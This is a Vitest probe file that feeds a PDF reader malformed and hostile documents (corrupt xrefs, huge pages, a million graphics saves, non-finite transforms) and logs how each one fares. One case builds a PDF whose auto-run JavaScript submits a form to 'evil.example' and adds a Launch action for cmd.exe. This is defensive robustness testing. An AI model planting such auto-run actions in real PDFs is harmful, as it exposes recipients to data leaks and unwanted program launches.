import { describe, it, vi } from 'vitest';
import { appendFileSync } from 'node:fs';
import { pathToFileURL } from 'node:url';
import { PDFDocument, PDFName, PDFString, PDFDict, StandardFonts } from 'pdf-lib';
import { OPS } from 'pdfjs-dist/legacy/build/pdf.mjs';
import { attempt } from './hostile';

if (typeof (Promise as unknown as { try?: unknown }).try !== 'function') {
  (Promise as unknown as { try: (fn: (...a: unknown[]) => unknown, ...args: unknown[]) => Promise<unknown> }).try = (fn, ...args) => new Promise((resolve) => resolve(fn(...args)));
}
vi.mock('../lib/pdfWorkerEntry.ts?worker&url', () => ({ default: pathToFileURL(`${process.cwd()}/node_modules/pdfjs-dist/legacy/build/pdf.worker.mjs`).href }));

import { openPdf, setPdfImagePlacement } from '../lib/pdf';
import { pdfAsBook } from '../lib/pdfBook';
import { planPageImages, scanPageImages } from '../lib/pdfImages';

const out = (line: string) => appendFileSync(process.env.PROBE_OUT ?? '/tmp/probe.out', line + '\n');
const source = (bytes: Uint8Array) => ({ size: bytes.length, read: async (b: number, e: number) => bytes.slice(b, Math.min(e, bytes.length)) });
const text = (bytes: Uint8Array, a: number, b: number) => new TextDecoder('latin1').decode(bytes.slice(a, b));

async function plainPdf(mutate?: (doc: PDFDocument) => Promise<void> | void, pages = 1): Promise<Uint8Array> {
  const doc = await PDFDocument.create();
  const font = await doc.embedFont(StandardFonts.Helvetica);
  for (let i = 0; i < pages; i++) doc.addPage([400, 600]).drawText(`Hello page ${i + 1} some text to extract from this page`, { x: 20, y: 500, size: 12, font });
  await mutate?.(doc);
  return doc.save({ useObjectStreams: false });
}
async function readAllPages(bytes: Uint8Array, limit = 3) {
  const handle = await openPdf(source(bytes), 'Fallback');
  const book = pdfAsBook(handle);
  const lens: number[] = [];
  for (let i = 0; i < Math.min(limit, handle.numPages); i++) lens.push((await handle.loadPage(i)).html.length);
  const pages = handle.numPages;
  book.close();
  return `${pages} pages; html lengths ${lens.join(',')}`;
}

describe('probe: PDF', () => {
  it('runs', async () => {
    const good = await plainPdf();
    const png = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0, 0x90, 0x77, 0x53, 0xde, 0, 0, 0, 12, 0x49, 0x44, 0x41, 0x54, 8, 0xd7, 0x63, 0xf8, 0xcf, 0xc0, 0, 0, 3, 1, 1, 0, 0x18, 0xdd, 0x8d, 0xb0, 0, 0, 0, 0, 0x49, 0x45, 0x4e, 0x44, 0xae, 0x42, 0x60, 0x82]);
    const cases: Array<[string, () => Promise<unknown>]> = [
      ['not a PDF at all', async () => readAllPages(new TextEncoder().encode('hello this is plain text, not a pdf'))],
      ['empty file', async () => readAllPages(new Uint8Array(0))],
      ['truncated to half', async () => readAllPages(good.slice(0, good.length >> 1))],
      ['truncated to 20 bytes', async () => readAllPages(good.slice(0, 20))],
      ['corrupt xref offsets', async () => { const t = text(good, 0, good.length); const i = t.lastIndexOf('startxref'); const b = good.slice(); b.set(new TextEncoder().encode('startxref\n999999\n%%EOF'), i); return readAllPages(b); }],
      ['garbage xref table', async () => { const t = text(good, 0, good.length); const i = t.indexOf('xref\n'); const b = good.slice(); for (let k = i + 5; k < i + 80; k++) b[k] = 0x78; return readAllPages(b); }],
      ['zero pages', async () => { const d = await PDFDocument.create(); return readAllPages(await d.save()); }],
      ['absurd page size 1e9 x 1e9', async () => readAllPages(await plainPdf((d) => { d.getPage(0).setMediaBox(0, 0, 1e9, 1e9); }))],
      ['zero-size page', async () => readAllPages(await plainPdf((d) => { d.getPage(0).setMediaBox(0, 0, 0, 0); }))],
      ['negative / inverted media box', async () => readAllPages(await plainPdf((d) => { d.getPage(0).setMediaBox(500, 700, -100, -100); }))],
      ['page rotation 7 (invalid)', async () => readAllPages(await plainPdf((d) => { d.getPage(0).node.set(PDFName.of('Rotate'), d.context.obj(7)); }))],
      ['2,000 pages', async () => readAllPages(await plainPdf(undefined, 2000), 2)],
      ['JavaScript OpenAction and Launch action', async () => readAllPages(await plainPdf((d) => {
        const js = d.context.obj({ S: 'JavaScript', JS: PDFString.of('app.alert(1); this.submitForm("http://evil.example")') });
        d.catalog.set(PDFName.of('OpenAction'), js);
        const launch = d.context.obj({ S: 'Launch', F: PDFString.of('cmd.exe') });
        const annot = d.context.obj({ Type: 'Annot', Subtype: 'Link', Rect: [0, 0, 400, 600], A: launch });
        d.getPage(0).node.set(PDFName.of('Annots'), d.context.obj([d.context.register(annot)]));
        d.catalog.set(PDFName.of('Names'), d.context.obj({ JavaScript: { Names: [PDFString.of('x'), d.context.register(js as unknown as PDFDict)] } }));
      }))],
      ['URI link annotation', async () => readAllPages(await plainPdf((d) => { const a = d.context.obj({ Type: 'Annot', Subtype: 'Link', Rect: [0, 0, 400, 600], A: { S: 'URI', URI: PDFString.of('http://evil.example/') } }); d.getPage(0).node.set(PDFName.of('Annots'), d.context.obj([d.context.register(a)])); }))],
      ['broken embedded font program', async () => { const b = await plainPdf(); const t = text(b, 0, b.length); const i = t.indexOf('/BaseFont'); const c = b.slice(); c.set(new TextEncoder().encode('/BaseFont /Zzzzzzzz'), i); return readAllPages(c); }],
      ['content stream garbage', async () => readAllPages(await plainPdf((d) => { const s = d.context.stream('BT /F1 12 Tf (unterminated 1 0 0 1 q q q Q Q Q Q Q Q cm cm cm ET %%%% \u0000\u0001', {}); d.getPage(0).node.set(PDFName.of('Contents'), d.context.register(s)); }))],
      ['content stream with 1,000,000 saves', async () => readAllPages(await plainPdf((d) => { const s = d.context.stream('q\n'.repeat(1_000_000), {}); d.getPage(0).node.set(PDFName.of('Contents'), d.context.register(s)); }))],
      ['3,000 distinct 40pt images on one page (M2b path)', async () => { setPdfImagePlacement(true); const doc = await PDFDocument.create(); const font = await doc.embedFont(StandardFonts.Helvetica); const page = doc.addPage([600, 800]); page.drawText('A page with some text that is long enough to count as a text page', { x: 20, y: 780, size: 10, font }); for (let i = 0; i < 3000; i++) { const p = new Uint8Array(png); p[20] = i & 255; p[19] = (i >> 8) & 255; const img = await doc.embedPng(png); page.drawImage(img, { x: (i % 40) * 14, y: 40 + Math.floor(i / 40) * 9, width: 40, height: 40 }); } return readAllPages(await doc.save({ useObjectStreams: false }), 1); }],
      ['hostile transforms: NaN, Infinity, zero, huge, deep restore underflow', async () => {
        const ops: number[] = []; const args: unknown[] = [];
        const push = (op: number, a?: unknown) => { ops.push(op); args.push(a ?? null); };
        for (let i = 0; i < 200000; i++) push(OPS.restore);
        push(OPS.transform, [NaN, 0, 0, NaN, 0, 0]); push(OPS.paintImageXObject, ['a', 1, 1]);
        push(OPS.transform, [Infinity, 0, 0, 1, 0, 0]); push(OPS.paintImageXObject, ['b', 1, 1]);
        push(OPS.transform, [0, 0, 0, 0, 0, 0]); push(OPS.paintImageXObject, ['c', 1, 1]);
        push(OPS.transform, [1e308, 0, 0, 1e308, 0, 0]); push(OPS.paintImageXObject, ['d', 1, 1]);
        push(OPS.paintFormXObjectBegin, [null, [0, 0, NaN, NaN]]); push(OPS.paintImageXObject, ['e', 1, 1]);
        push(OPS.paintFormXObjectBegin, ['bad', 'bad']); push(OPS.paintImageXObject, ['f', 1, 1]);
        push(OPS.constructPath, [OPS.endPath, [[0, NaN, NaN, 1, Infinity, 0]], [NaN, NaN, NaN, NaN]]); push(OPS.clip);
        const found = scanPageImages({ fnArray: ops, argsArray: args });
        const plan = planPageImages(found, [{ str: 'x', x0: 10, x1: 100, y0: 700, y1: 712 }], [{ top: 712, bottom: 700 }], { width: 600, height: 800, rotate: 0 });
        const placedBad = plan.kind === 'place' && plan.figures.some((f) => ![f.image.box.x0, f.image.box.x1, f.image.box.y0, f.image.box.y1, f.widthShare].every(Number.isFinite));
        return `${found.length} images found; plan ${plan.kind}${plan.kind === 'fallback' ? ' ' + plan.reason : ''}; non-finite figure placed: ${placedBad}`;
      }],
    ];
    const only = process.env.PROBE_CASE;
    if (only === undefined) {
      out(`PROBECOUNT ${cases.length}`);
      cases.forEach(([n], i) => out(`PROBENAME ${i} ${n}`));
      return;
    }
    for (const [name, run] of cases.filter((_, i) => String(i) === only)) {
      const r = await attempt(name, run, 80000);
      out(`PROBE pdf | ${name} | ${r.outcome} ${r.ms}ms ${r.message ?? ''} ${r.outcome === 'ok' ? String(JSON.stringify(r.result ?? '')).slice(0, 140) : ''}`);
    }
  }, 900000);
});
